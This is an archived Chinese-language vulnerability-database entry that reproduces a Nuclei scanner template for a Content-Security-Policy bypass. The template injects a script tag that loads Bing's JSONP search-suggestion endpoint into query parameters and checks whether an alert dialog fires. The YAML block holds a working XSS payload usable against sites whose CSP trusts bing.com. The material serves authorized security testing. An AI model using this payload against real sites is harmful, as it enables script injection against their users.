---
title: 'bing-api-csp-bypass: Content-Security-Policy Bypass - Bing API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Bing API
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/bing-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/Pyqlm0Tt-rBRsb9a0N1_Sv_0q6_NP73T_eA3bKi-8NB9zNAXWDR-Aaa12efYVT51kKBjWOZcpaNl0YENUsmMz78L9udjG60WLblZZ8aOBMMqMw
references:
- https://learn.microsoft.com/en-us/answers/questions/1520496/content-security-policy-is-blocking-the-bingmaps-v
- https://stackoverflow.com/questions/35392565/cordova-bing-maps-content-security-policy
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://infosecwriteups.com/a-bug-hunters-guide-to-csp-bypasses-part-1-69b606fd2699
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ibm-api-csp-bypass.yaml
- https://cspbypass.com/
- https://www.vaadata.com/en/blog/content-security-policy-bypass-techniques-and-security-best-practices/
- https://payatu.com/blog/content-security-policy/
---

# bing-api-csp-bypass: Content-Security-Policy Bypass - Bing API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Pyqlm0Tt-rBRsb9a0N1_Sv_0q6_NP73T_eA3bKi-8NB9zNAXWDR-Aaa12efYVT51kKBjWOZcpaNl0YENUsmMz78L9udjG60WLblZZ8aOBMMqMw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Bing API
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: bing-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - Bing API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,bing-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "bing.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: bing_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://api.bing.com/osjson.aspx?query=x&JsonType=callback&JsonCallback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "bing_api_csp_xss == true"
# digest: 4b0a00483046022100f3b121c2613ebce02a4c56edb20617b781e1c7dc9b9d39b3a9d0e6fb3f1d0b8a022100877bbecfc79630ccd2775609a3adf0f5f1f62a06ae45dfc33a020118f3dc7dd5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_bing-api-csp-bypass-content-security-policy-bypass-bing-api.yaml`](../../pocs/2025/2025_bing-api-csp-bypass-content-security-policy-bypass-bing-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/bing-api-csp-bypass.yaml
- https://learn.microsoft.com/en-us/answers/questions/1520496/content-security-policy-is-blocking-the-bingmaps-v
- https://stackoverflow.com/questions/35392565/cordova-bing-maps-content-security-policy
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://infosecwriteups.com/a-bug-hunters-guide-to-csp-bypasses-part-1-69b606fd2699
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ibm-api-csp-bypass.yaml
- https://cspbypass.com/
- https://www.vaadata.com/en/blog/content-security-policy-bypass-techniques-and-security-best-practices/
- https://payatu.com/blog/content-security-policy/
